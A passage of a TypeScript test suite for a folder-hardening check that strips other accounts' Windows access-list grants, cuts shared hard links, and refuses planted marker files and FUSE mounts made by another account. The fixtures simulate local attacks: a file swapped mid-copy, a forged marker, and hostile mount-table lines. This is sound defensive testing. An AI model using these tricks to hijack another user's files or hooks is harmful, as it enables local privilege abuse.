        ['on a file whose list is protected from its folder\u2019s', `D:PAI(A;ID;FA;;;${ANOTHER_ACCOUNT})(A;;FA;;;SY)(A;;FA;;;BA)(A;;FA;;;${USER})`, `D:PAI(A;;FA;;;SY)(A;;FA;;;BA)(A;;FA;;;${USER})`],
        ['to LOCAL SERVICE, by its alias, to pass down', `D:AI(A;OICIID;FA;;;LS)${INHERITED_BELOW}`, `D:AI${INHERITED_BELOW}`],
      ])('removes a grant marked inherited %s, and records the marker', async (_case, list, kept) => {
        const entry = write(path.join(config, 'projects', 'p', 'session.jsonl'), 0o600);
        ownerAnswers({ owners: { [entry]: descriptor(list) }, lists: { [entry]: list } });

        expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

        expect(restores).toEqual([{ parent: path.dirname(entry), name: '\ufeffsession.jsonl', sddl: kept }]);
        expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(true);
      });

      /* A list that admits the user only through a group, as `icacls
       * /inheritance:r /grant Users:F` or a copy that keeps a list leaves,
       * would admit no one, or only SYSTEM and Administrators, once the
       * group's grant goes, so the user gets full control of their own entry,
       * on a folder passed down below it, among the list's own entries. */
      it.each([
        ['a file whose protected list grants only Users', 'file', 'D:PAI(A;;FA;;;BU)', `D:PAI(A;;FA;;;${USER})`],
        ['a file whose protected list grants Authenticated Users beside SYSTEM and Administrators', 'file', 'D:PAI(A;;FA;;;SY)(A;;FA;;;BA)(A;;0x1301bf;;;AU)', `D:PAI(A;;FA;;;SY)(A;;FA;;;BA)(A;;FA;;;${USER})`],
        ['a folder whose protected list grants only Users, below it too', 'folder', 'D:PAI(A;OICI;FA;;;BU)', `D:PAI(A;OICI;FA;;;${USER})`],
        ['a file that inherits nothing for the user and grants Users itself', 'file', 'D:AI(A;;FA;;;BU)(A;ID;FA;;;SY)(A;ID;FA;;;BA)', `D:AI(A;;FA;;;${USER})(A;ID;FA;;;SY)(A;ID;FA;;;BA)`],
        ['a file that leaves the user only read', 'file', `D:PAI(A;;FR;;;${USER})(A;;FA;;;BU)`, `D:PAI(A;;FR;;;${USER})(A;;FA;;;${USER})`],
        // A grant the folder only passes down gives the user nothing on the folder itself.
        ['a folder whose protected list gives the user an inherit-only grant', 'folder', `D:PAI(A;OICIIO;FA;;;${USER})(A;OICI;FA;;;BU)`, `D:PAI(A;OICIIO;FA;;;${USER})(A;OICI;FA;;;${USER})`],
        // A grant on the folder alone leaves each entry below that inherits its list admitting no one.
        ['a folder whose protected list gives the user the folder alone', 'folder', `D:PAI(A;;FA;;;${USER})(A;OICI;FA;;;BU)`, `D:PAI(A;;FA;;;${USER})(A;OICI;FA;;;${USER})`],
        ['a folder whose protected list gives the user a grant one level down', 'folder', `D:PAI(A;OICINP;FA;;;${USER})(A;OICI;FA;;;BU)`, `D:PAI(A;OICINP;FA;;;${USER})(A;OICI;FA;;;${USER})`],
      ])('gives the user full control of %s once the grant goes', async (_case, kind, list, kept) => {
        const entry = path.join(config, 'projects', 'p', 'session');
        if (kind === 'folder') folder(entry, 0o700);
        else write(entry, 0o600);
        ownerAnswers({ owners: { [entry]: descriptor(list) }, lists: { [entry]: list } });

        expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

        expect(restores).toEqual([{ parent: path.dirname(entry), name: '\ufeffsession', sddl: kept }]);
      });

      /* Windows refuses a rename over a read-only file, so the name goes
       * aside first; each step that fails leaves the name holding a whole
       * file, and no copy behind. */
      describe('the copy of a file with a second name', () => {
        let shared: string;
        let notes: string;
        let sharedFile: bigint;
        beforeEach(() => {
          shared = write(path.join(root, 'team', 'notes.md'), 0o644, 'team notes\n');
          notes = path.join(config, 'notes.md');
          fs.linkSync(shared, notes);
          sharedFile = fs.lstatSync(shared, { bigint: true }).ino;
          const list = `D:AI(A;;FR;;;${ANOTHER_ACCOUNT})${INHERITED_BELOW}`;
          ownerAnswers({ owners: { [notes]: descriptor(list) }, lists: { [notes]: list } });
        });
        const leftovers = () => fs.readdirSync(config).filter((name) => name.endsWith('.tmp') || name.endsWith('.old'));
        /* What a copy that stops before the name is set aside leaves: the
         * entry refused, no copy, the other name holding the file it held, and
         * no marker, so the check runs again at the next task. */
        const expectRefusedAndLeftAsItWas = async () => {
          expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'access-list', entry: notes });
          expect(fs.readdirSync(config).filter((name) => name.endsWith('.tmp'))).toEqual([]);
          expect([fs.lstatSync(shared, { bigint: true }).ino, fs.readFileSync(shared, 'utf8')]).toEqual([sharedFile, 'team notes\n']);
          expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
        };

        it('leaves the name as it was, and no copy, when the name can’t be renamed aside', async () => {
          control.renameFailCode = 'EPERM';
          control.renameFailTimes = 1;

          await expectRefusedAndLeftAsItWas();

          expect([fs.lstatSync(notes).ino, fs.lstatSync(notes).nlink]).toEqual([fs.lstatSync(shared).ino, 2]);
          expect(leftovers()).toEqual([]);
        });

        /* The copy is checked against the file the check read, so a name
         * another account swapped since is neither set aside nor replaced. */
        it('refuses the entry, and leaves the name it found swapped and no copy, when the name holds another file by the copy', async () => {
          control.beforeCopyFile = (source) => {
            const swapped = write(`${source}.swapped`, 0o644, 'planted\n');
            fs.renameSync(swapped, source);
          };

          await expectRefusedAndLeftAsItWas();

          expect([fs.readFileSync(notes, 'utf8'), fs.lstatSync(notes).nlink]).toEqual(['planted\n', 1]);
          expect(leftovers()).toEqual([]);
        });

        it('puts the name back, and leaves no copy, when the copy can’t be renamed into its place', async () => {
          control.renameFailCode = 'EBUSY';
          control.renameFailSkip = 1;
          control.renameFailTimes = 1;

          expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'access-list', entry: notes });

          expect([fs.lstatSync(notes).ino, fs.lstatSync(notes).nlink]).toEqual([fs.lstatSync(shared).ino, 2]);
          expect(fs.readFileSync(notes, 'utf8')).toBe('team notes\n');
          expect(leftovers()).toEqual([]);
        });

        it('leaves no copy, and names where the file is, when neither the copy nor the name it set aside can take the name', async () => {
          control.renameFailCode = 'EBUSY';
          control.renameFailSkip = 1;
          control.renameFailTimes = 2;

          expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'access-list', entry: notes });

          const [aside] = leftovers();
          expect(leftovers()).toEqual([aside]);
          expect(aside).toMatch(/\.old$/);
          expect([fs.lstatSync(path.join(config, aside)).ino, fs.readFileSync(path.join(config, aside), 'utf8')]).toEqual([fs.lstatSync(shared).ino, 'team notes\n']);
          expect(warnings('private_files_left_a_file_under_the_name_it_set_it_aside_under')[0][4]).toEqual({ entry: notes, now: path.join(config, aside) });
        });

        it('refuses the entry, with the copy in its place, when the name it renamed aside can’t be removed', async () => {
          control.rmFailSuffix = '.old';

          expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'access-list', entry: notes });

          expect(fs.lstatSync(notes).ino).not.toBe(fs.lstatSync(shared).ino);
          expect(fs.readFileSync(notes, 'utf8')).toBe('team notes\n');
          expect(leftovers().filter((name) => name.endsWith('.tmp'))).toEqual([]);
        });
      });

      /* NTFS keeps one list per file, so a change of the list at config's name
       * would reach the team folder's name too. config's name gets its own
       * copy, which takes only what its folder passes down. */
      it('gives a file with a second name outside config its own copy there, and changes no list, so the other name keeps its grant', async () => {
        const shared = write(path.join(root, 'team', 'notes.md'), 0o644, 'team notes\n');
        const notes = path.join(config, 'notes.md');
        fs.linkSync(shared, notes);
        const list = `D:AI(A;;FR;;;${ANOTHER_ACCOUNT})${INHERITED_BELOW}`;
        ownerAnswers({ owners: { [notes]: descriptor(list) }, lists: { [notes]: list } });

        expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

        expect(execFile.mock.calls.filter(([cmd]) => cmd === ICACLS)).toEqual([]);
        const [mine, theirs] = [fs.lstatSync(notes), fs.lstatSync(shared)];
        expect([mine.ino === theirs.ino, mine.nlink, theirs.nlink]).toEqual([false, 1, 1]);
        expect([fs.readFileSync(notes, 'utf8'), fs.readFileSync(shared, 'utf8')]).toEqual(['team notes\n', 'team notes\n']);
        expect(fs.readdirSync(config).filter((name) => name.endsWith('.tmp'))).toEqual([]);
        expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(true);
      });

      /* config's own list was set before this check runs
       * (`restrictToOwnerOnWindows`), so it passes no grant down. */
      it('removes a grant marked inherited from an entry directly in config, whose list the check doesn\u2019t read', async () => {
        const settings = write(path.join(config, 'settings.json'), 0o600);
        const list = `D:AI(A;ID;0x1200a9;;;${ANOTHER_ACCOUNT})${INHERITED_BELOW}`;
        ownerAnswers({ owners: { [settings]: descriptor(list) }, lists: { [settings]: list } });

        expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

        expect(restores).toEqual([{ parent: config, name: '\ufeffsettings.json', sddl: `D:AI${INHERITED_BELOW}` }]);
      });

      /* A list protected from its folder's takes nothing from it, so a new
       * list of the folder never replaces what that list holds, even when the
       * folder holds the same grant. */
      it('removes a grant marked inherited from a protected list below a folder that passes the same grant down, after the folder\u2019s', async () => {
        const projects = folder(path.join(config, 'projects'), 0o700);
        const session = write(path.join(projects, 'p.jsonl'), 0o600);
        const folderList = `D:AI(A;OICI;FA;;;${ANOTHER_ACCOUNT})${INHERITED_FOLDER}`;
        const fileList = `D:PAI(A;ID;FA;;;${ANOTHER_ACCOUNT})(A;;FA;;;SY)(A;;FA;;;BA)(A;;FA;;;${USER})`;
        ownerAnswers({ owners: { [projects]: descriptor(folderList), [session]: descriptor(fileList) }, lists: { [projects]: folderList, [session]: fileList } });

        expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

        expect(restores).toEqual([
          { parent: config, name: '\ufeffprojects', sddl: `D:AI${INHERITED_FOLDER}` },
          { parent: projects, name: '\ufeffp.jsonl', sddl: `D:PAI(A;;FA;;;SY)(A;;FA;;;BA)(A;;FA;;;${USER})` },
        ]);
      });

      /* The protected folder passes the grant down to the entries below it,
       * and its new list reaches them once the grant goes from it. */
      it('removes a grant marked inherited from a protected folder, and changes nothing below it that inherits that grant from it', async () => {
        const projects = folder(path.join(config, 'projects'), 0o700);
        const p = folder(path.join(projects, 'p'), 0o700);
        const session = write(path.join(p, 'session.jsonl'), 0o600);
        const folderList = `D:PAI(A;OICIID;FA;;;LS)(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})`;
        const fileList = `D:AI(A;ID;FA;;;LS)${INHERITED_BELOW}`;
        ownerAnswers({ owners: { [p]: descriptor(folderList), [session]: descriptor(fileList) }, lists: { [p]: folderList, [session]: fileList } });

        expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

        expect(icaclsTargets()).toEqual([p, projects]);
        expect(restores).toEqual([{ parent: projects, name: '\ufeffp', sddl: `D:PAI(A;OICI;FA;;;SY)(A;OICI;FA;;;BA)(A;OICI;FA;;;${USER})` }]);
      });

      it.each([
        ['Windows refuses its new list', { restoreFails: true }, 1],
        ['its saved list can’t be read whole', {}, 0],
      ])('refuses the entry, naming it as one it could not give a private list, and records no marker, when %s', async (_case, tools, restoreCount) => {
        const settings = write(path.join(config, 'settings.json'), 0o600);
        const list = `D:AI(A;;FA;;;${ANOTHER_ACCOUNT})${INHERITED_BELOW}`;
        ownerAnswers({ owners: { [settings]: descriptor(list) }, lists: { [settings]: restoreCount === 0 ? `${list}X` : list }, ...tools });

        expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'refused', refusal: 'access-list', entry: settings });

        expect(restores).toHaveLength(restoreCount);
        expect(fs.existsSync(path.join(config, HARD_LINKS_CUT_MARKER))).toBe(false);
        expect(warnings('private_files_could_not_remove_a_grant_to_another_account')).toHaveLength(1);
      });

      it('gives icacls `\\\\?\\` on an entry, and on its folder, whose path needs it', async () => {
        const deep = write(path.join(config, 'projects', 'p'.repeat(120), 's'.repeat(120), 'session.jsonl'), 0o600);
        const list = `D:AI(A;;FA;;;${ANOTHER_ACCOUNT})${INHERITED_BELOW}`;
        namespacedPaths.asOnWindows = true;
        ownerAnswers({ owners: { [`\\\\?\\${deep}`]: descriptor(list) }, lists: { [`\\\\?\\${deep}`]: list } });

        expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

        expect(restores).toEqual([{ parent: `\\\\?\\${path.dirname(deep)}`, name: '\ufeffsession.jsonl', sddl: `D:AI${INHERITED_BELOW}` }]);
      });

      /* `/restore` reaches the entry by its folder's path and the name, which
       * together are as long as the entry's own path. */
      it('gives icacls `\\\\?\\` on the folder of an entry whose path needs it, though the folder\u2019s own path doesn\u2019t', async () => {
        const projects = path.join(config, 'projects');
        const below = path.join(projects, 'p'.repeat(246 - projects.length));
        const entry = write(path.join(below, 'session.jsonl'), 0o600);
        expect([below.length, entry.length]).toEqual([247, 261]);
        const list = `D:AI(A;;FA;;;${ANOTHER_ACCOUNT})${INHERITED_BELOW}`;
        namespacedPaths.asOnWindows = true;
        ownerAnswers({ owners: { [`\\\\?\\${entry}`]: descriptor(list) }, lists: { [`\\\\?\\${entry}`]: list } });

        expect(await checkPrivateTreeOnce(config, WINDOWS)).toEqual({ kind: 'tightened', changed: 0, skipped: 0 });

        expect(icaclsTargets()).toEqual([`\\\\?\\${entry}`, `\\\\?\\${below}`]);
      });
    });
  });
});

/* On macOS another account can give its own 0600 file an access-list entry
 * that lets the user read it (`chmod +a`), which changes no mode bit. Planted
 * at a marker's name with the marker's own body, such a file meets every
 * marker condition but the owner's. */
describe('a 0600 file another account owns at a marker’s name, holding the marker’s body', () => {
  const plant = (marker: string) => {
    const planted = write(marker, 0o600, MARKER_BODY);
    control.ownedByAnotherAccount.add(planted);
    return planted;
  };

  it('does not count for the home pass, which runs and refuses the home by that file’s name', async () => {
    folder(home, 0o700);
    const planted = plant(path.join(home, PRIVATE_MODES_MARKER));
    const database = write(path.join(home, 'cowork.db'), 0o644);

    expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([planted]));

    expect(modeOf(database)).toBe(0o600);
    expect(fs.readFileSync(planted, 'utf8')).toBe(MARKER_BODY);
    expect(await tightenHomeOnce(home, LINUX)).toEqual(refusedFor([planted]));
  });

  /* anton trusts this marker as proof that its own walk found nothing to
   * refuse, so the cut records none while another account's entry is there. */
  it('does not count for the legacy ~/.anton cut, which runs, cuts, and records no marker while that file is there', async () => {
    const legacy = folder(path.join(root, '.anton'), 0o755);
    const planted = plant(path.join(legacy, HARD_LINKS_CUT_MARKER));
    const lessons = write(path.join(legacy, 'lessons.md'), 0o644);
    fs.linkSync(lessons, path.join(root, 'planted.md'));

    expect(await cutForeignHardLinksOnce(legacy, LINUX)).toEqual({ kind: 'left-unchecked', changed: 1, skipped: 0, unchecked: 1 });

    expect(fs.lstatSync(lessons).nlink).toBe(1);
    expect(fs.existsSync(`${planted}.done`)).toBe(false);
  });

  it('does not count for the check below config, which refuses that file as another account’s', async () => {
    const config = folder(path.join(root, 'repo', '.claude-mindshub', 'config'), 0o700);
    const planted = plant(path.join(config, HARD_LINKS_CUT_MARKER));

    expect(await checkPrivateTreeOnce(config, LINUX)).toEqual({ kind: 'refused', refusal: 'another-owner', entry: planted });

    expect(fs.existsSync(`${planted}.done`)).toBe(false);
  });
});

describe('checkPrivateEntries', () => {
  let dir: string;
  beforeEach(() => {
    dir = folder(path.join(root, 'repo', '.claude-mindshub'), 0o700);
  });

  const refusalOf = async (run: Promise<void>) => {
    try {
      await run;
    } catch (err) {
      return err;
    }
    return null;
  };

  it('passes the user’s own entries and missing ones', async () => {
    folder(path.join(dir, 'config'), 0o700);
    await expect(checkPrivateEntries(dir, ['config', 'tasks'], LINUX)).resolves.toBeUndefined();
  });

  it('refuses an entry another account owns, naming it', async () => {
    const config = folder(path.join(dir, 'config'), 0o755);
    control.ownedByAnotherAccount = new Set([config]);

    const refusal = await refusalOf(checkPrivateEntries(dir, ['config', 'tasks'], LINUX));

    expect(refusal).toBeInstanceOf(PrivateFolderError);
    expect(refusal).toMatchObject({ refusal: 'another-owner', entry: config });
  });

  /* fusermount lets any account that can write a folder mount there, as an
   * older build's group-writable `tasks` let one, and its daemon answers each
   * lookup there as it likes, the user's own folder included. */
  it.each([
    ['at config', () => path.join(dir, 'config')],
    ['at tasks', () => path.join(dir, 'tasks')],
    ['at a task’s checkout below tasks', () => path.join(dir, 'tasks', 't1', 'src')],
  ])('refuses the top of a FUSE mount another account made %s, by the mount table, before any lookup of it', async (_case, top) => {
    const mounted = folder(top(), 0o700);
    control.mountInfo = `36 25 0:50 / ${mounted} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
    control.lstatFails = new Map([[mounted, 'EIO']]);

    const refusal = await refusalOf(checkPrivateEntries(dir, ['config', 'tasks'], LINUX));

    // Named as a mount, so Code mode's message says to unmount it.
    expect(refusal).toMatchObject({ refusal: 'others-fuse-mount', entry: mounted, named: { entries: [mounted], count: 1, mounts: { entries: [mounted], count: 1 } } });
  });

  /* The check finds such a mount at `tasks` by the table's path first, so a
   * failed lstat on another account's way to a mount elsewhere, as for a
   * path past PATH_MAX after that account renamed the folders above its
   * mount, takes nothing from it. Each case makes that mount's folder and
   * returns its top. */
  it.each([
    ['a path past PATH_MAX', () => path.join(desktopMountElsewhere(4243), ...Array.from({ length: 20 }, (_, at) => String(at).padStart(250, '0')), 'mnt')],
    ['a folder whose lstat fails with EIO', () => {
      const top = desktopMountElsewhere(4242);
      control.lstatFails.set(path.dirname(top), 'EIO');
      return top;
    }],
  ])('refuses the top of a FUSE mount another account made at tasks, before any lookup of it, while another such mount sits at %s', async (_case, makeTop) => {
    const top = folder(path.join(dir, 'tasks'), 0o700);
    const line = (mountPoint: string, id: number) => `${id} 25 0:50 / ${mountPoint} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
    control.mountInfo = line(top, 36) + line(makeTop(), 37);
    control.syncLookupsFail = new Set([top]);

    const refusal = await refusalOf(checkPrivateEntries(dir, ['config', 'tasks'], LINUX));

    expect(refusal).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(control.syncLookups).toEqual([]);
  });

  /* A mount the table names at `tasks` by its path refuses the task whatever
   * an lstat of the folder that holds it gives, as on a share that fails one
   * for a while. */
  it('refuses the top of a FUSE mount another account made at tasks, by the table’s path, where the lstat of the folder that holds it fails', async () => {
    const top = folder(path.join(dir, 'tasks'), 0o700);
    control.mountInfo = `36 25 0:50 / ${top} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
    control.lstatFails.set(dir, 'EIO');
    control.syncLookupsFail = new Set([top]);

    const refusal = await refusalOf(checkPrivateEntries(dir, ['config', 'tasks'], LINUX));

    expect(refusal).toMatchObject({ refusal: 'others-fuse-mount', entry: top, named: { mounts: { entries: [top], count: 1 } } });
    expect(control.syncLookups).toEqual([]);
  });

  /* A top the table names at `tasks` by its path refuses the task too where
   * the check's look off its way, for another such mount far away, fails
   * with EIO in a folder it can't list, and the check looks nothing up at
   * `tasks`. */
  it('refuses the top of a FUSE mount another account made at tasks, by the table’s path, where a look off the way for another such mount fails with EIO', async () => {
    folder(path.join(dir, 'config'), 0o700);
    const top = folder(path.join(dir, 'tasks'), 0o700);
    const far = desktopMountElsewhere(4242);
    const line = (mountPoint: string, id: number) => `${id} 25 0:50 / ${mountPoint} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
    control.mountInfo = line(top, 36) + line(far, 37);
    control.readdirFails.set(path.dirname(root), 'EACCES');
    control.lstatFails.set(path.join(path.dirname(root), path.relative(path.dirname(root), far).split(path.sep)[0]), 'EIO');
    control.syncLookupsFail = new Set([top]);

    const refusal = await refusalOf(checkPrivateEntries(dir, ['config', 'tasks'], LINUX));

    expect(refusal).toMatchObject({ refusal: 'others-fuse-mount', entry: top, named: { mounts: { entries: [top], count: 1 } } });
    expect(control.syncLookups).toEqual([]);
  });

  /* A table that spells `tasks` another way than the folder lists it, as
   * `TASKS` on a filesystem that ignores case, names a mount below it by
   * that spelling, and the check still finds it below `tasks`: the folder
   * lists `tasks` and not `TASKS`, so the check compares the device and
   * inode of the entry each name finds. The fs fake finds `TASKS` as
   * `tasks`. */
  it('refuses the top of a FUSE mount another account made below tasks, where the table spells tasks in another case, before any lookup there', async () => {
    folder(path.join(dir, 'config'), 0o700);
    const tasks = folder(path.join(dir, 'tasks'), 0o700);
    const mounted = folder(path.join(tasks, 't1'), 0o700);
    const top = path.join(dir, 'TASKS', 't1');
    control.respelled.set(path.join(dir, 'TASKS'), tasks);
    control.mountInfo = `36 25 0:50 / ${top} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
    control.syncLookupsFail = new Set([mounted, top]);

    const refusal = await refusalOf(checkPrivateEntries(dir, ['config', 'tasks'], LINUX));

    expect(refusal).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(control.syncLookups).toEqual([]);
  });

  /* A project reached through a link names such a mount by its path through
   * the link, but one the table spells another way than the project's real
   * path, as `TEAM` for `team`, by the table's own spelling, since no path
   * through the link spells it. The fs fake finds `TEAM` as `team`. */
  it('names the top of a FUSE mount another account made at tasks as the table spells it, where the project is reached through a link and the table spells a folder above it another way', async () => {
    const team = folder(path.join(root, 'srv', 'team'), 0o755);
    const real = folder(path.join(team, 'proj', '.claude-mindshub'), 0o700);
    folder(path.join(real, 'config'), 0o700);
    folder(path.join(real, 'tasks'), 0o700);
    fs.symlinkSync(path.join(team, 'proj'), path.join(root, 'w'));
    const top = path.join(root, 'srv', 'TEAM', 'proj', '.claude-mindshub', 'tasks');
    control.respelled.set(path.join(root, 'srv', 'TEAM'), team);
    control.mountInfo = `36 25 0:50 / ${top} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
    control.syncLookupsFail = new Set([path.join(real, 'tasks'), top]);

    const refusal = await refusalOf(checkPrivateEntries(path.join(root, 'w', '.claude-mindshub'), ['config', 'tasks'], LINUX));

    expect(refusal).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(control.syncLookups).toEqual([]);
  });

  /* On a filesystem that ignores case, a lookup of `tasks` finds `TASKS`, so
   * another account that mounts there through that spelling, while an older
   * build leaves `tasks` open to it, has the table name its top `TASKS`. By
   * the start gate's listing rule, a folder that holds such a top as one of
   * its entries passes a name only where its listing shows that name and the
   * top's own name byte for byte, so the check refuses where the folder
   * lists only `TASKS`, and where it can't list the folder. */
  it.each([
    ['lists only that spelling', null],
    ['can’t be listed', 'EACCES'],
  ])('refuses the top of a FUSE mount another account made at a name that differs from tasks only in case, where the folder %s, before any lookup there', async (_case, listingFails) => {
    const top = folder(path.join(dir, 'TASKS'), 0o700);
    control.mountInfo = `36 25 0:50 / ${top} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
    control.syncLookupsFail = new Set([top, path.join(dir, 'tasks')]);
    if (listingFails !== null) control.readdirFails.set(dir, listingFails);

    const refusal = await refusalOf(checkPrivateEntries(dir, ['config', 'tasks'], LINUX));

    expect(refusal).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(control.syncLookups).toEqual([]);
  });

  /* vfat and exFAT drop the dots at a name's end, so a lookup of `tasks`
   * finds the entry another account mounted on through `tasks.`, which the
   * table names so, while the folder lists that entry as `tasks` alone: a
   * top whose own name the listing doesn't show may sit on any entry there. */
  it('refuses the top of a FUSE mount another account made at tasks with a dot at its end, which the folder doesn’t list, before any lookup there', async () => {
    const tasks = folder(path.join(dir, 'tasks'), 0o700);
    const top = path.join(dir, 'tasks.');
    control.mountInfo = `36 25 0:50 / ${top} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
    control.syncLookupsFail = new Set([top, tasks]);

    const refusal = await refusalOf(checkPrivateEntries(dir, ['config', 'tasks'], LINUX));

    expect(refusal).toMatchObject({ refusal: 'others-fuse-mount', entry: top });
    expect(control.syncLookups).toEqual([]);
  });

  /* A folder lists each entry once, by the name it was made with, and on a
   * filesystem that finds an entry by other names too, as vfat, a lookup of
   * a name the folder doesn't list may find any entry there. So where the
   * folder doesn't list `tasks`, as before Cowork makes it, another account's
   * mount on an entry it lists may answer that lookup, and the check refuses
   * the task, naming that top, by the start gate's listing rule. Since the
   * folder lists that top's own name, a folder made at `tasks` is listed by
   * it, so the refusal also gives `tasks` as the folder to make, by the path
   * the check was given, through a link too. */
  it.each([
    ['', (made: string) => made],
    [', through a link to the project', (made: string) => {
      fs.symlinkSync(path.dirname(made), path.join(root, 'w'));
      return path.join(root, 'w', path.basename(made));
    }],
  ])('refuses a FUSE mount another account made on another entry the folder lists, where the folder doesn’t list tasks, before any lookup there, and says to make tasks%s', async (_case, reach) => {
    folder(path.join(dir, 'config'), 0o700);
    const top = folder(path.join(dir, 'notes'), 0o700);
    control.mountInfo = `36 25 0:50 / ${top} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
    control.syncLookupsFail = new Set([top, path.join(dir, 'tasks')]);
    const checked = reach(dir);

    const refusal = await refusalOf(checkPrivateEntries(checked, ['config', 'tasks'], LINUX));

    expect(refusal).toMatchObject({ refusal: 'others-fuse-mount', entry: path.join(checked, 'notes'), missing: path.join(checked, 'tasks'), named: { mounts: { entries: [path.join(checked, 'notes')], count: 1 } } });
    expect(control.syncLookups).toEqual([]);
  });

  /* A name that only starts as `tasks` does names another entry, which the
   * folder lists beside `config` and `tasks`, and a mount there is none at
   * or below either. */
  it('passes another account’s FUSE mount at a name that only starts as tasks does, where the folder lists config and tasks', async () => {
    folder(path.join(dir, 'config'), 0o700);
    folder(path.join(dir, 'tasks'), 0o700);
    const top = folder(path.join(dir, 'tasks-old'), 0o700);
    control.mountInfo = `36 25 0:50 / ${top} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
    control.syncLookupsFail = new Set([top]);

    await expect(checkPrivateEntries(dir, ['config', 'tasks'], LINUX)).resolves.toBeUndefined();
    expect(control.syncLookups).toEqual([]);
  });

  /* A filesystem that keeps case lists both `tasks` and `TASKS`, but one
   * mounted with `nocase` can find the entry another account mounted on by
   * either name, so a listed `tasks` that folds to the own name of such a
   * top there refuses the task, naming that top, with no folder to make. */
  it.skipIf(FOLDS_CASE)('refuses the user’s own tasks beside another account’s FUSE mount whose top differs from it only in case, before any lookup there', async () => {
    folder(path.join(dir, 'config'), 0o700);
    const tasks = folder(path.join(dir, 'tasks'), 0o700);
    const top = folder(path.join(dir, 'TASKS'), 0o700);
    control.mountInfo = `36 25 0:50 / ${top} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
    control.syncLookupsFail = new Set([top, tasks]);

    const refusal = await refusalOf(checkPrivateEntries(dir, ['config', 'tasks'], LINUX));

    expect(refusal).toMatchObject({ refusal: 'others-fuse-mount', entry: top, named: { mounts: { entries: [top], count: 1 } } });
    expect((refusal as PrivateFolderError).missing).toBeUndefined();
    expect(control.syncLookups).toEqual([]);
  });

  it('passes the top of a FUSE mount the user made below tasks', async () => {
    const mounted = folder(path.join(dir, 'tasks', 't1'), 0o700);
    control.mountInfo = `36 25 0:50 / ${mounted} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs me@host:/ rw,user_id=${process.getuid!()},group_id=0,allow_other\n`;

    await expect(checkPrivateEntries(dir, ['config', 'tasks'], LINUX)).resolves.toBeUndefined();
  });

  /* Every synchronous lookup of the folder fails, as that account's daemon
   * can fail one, so a pin that looked it up first would throw EIO. */
  it('refuses to pin a Code mode folder that is itself the top of a FUSE mount another account made, before any lookup of it', () => {
    control.mountInfo = `36 25 0:50 / ${dir} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
    control.lstatFails = new Map([[dir, 'EIO']]);
    control.syncLookupsFail = new Set([dir]);

    expect(() => pinPrivateDir(dir, { ...LINUX, allowHomeLink: false })).toThrow(`Another account's FUSE mount at ${dir}`);
    expect(control.syncLookups).toEqual([]);
  });

  /* A task's checkout would be written below that top too, as with such a
   * mount at `tasks`, and that account's daemon could serve the settings
   * whose hooks Claude Code runs as the user. */
  it('refuses to pin a Code mode folder below the top of a FUSE mount another account made, as in a project inside it, before any lookup there', () => {
    const mounted = folder(path.join(root, 'share'), 0o755);
    const inside = path.join(folder(path.join(mounted, 'repo'), 0o755), '.claude-mindshub');
    control.mountInfo = `36 25 0:50 / ${mounted} rw,nosuid,nodev,relatime shared:1 - fuse.sshfs mallory@host:/ rw,user_id=${process.getuid!() + 1},group_id=0,allow_other\n`;
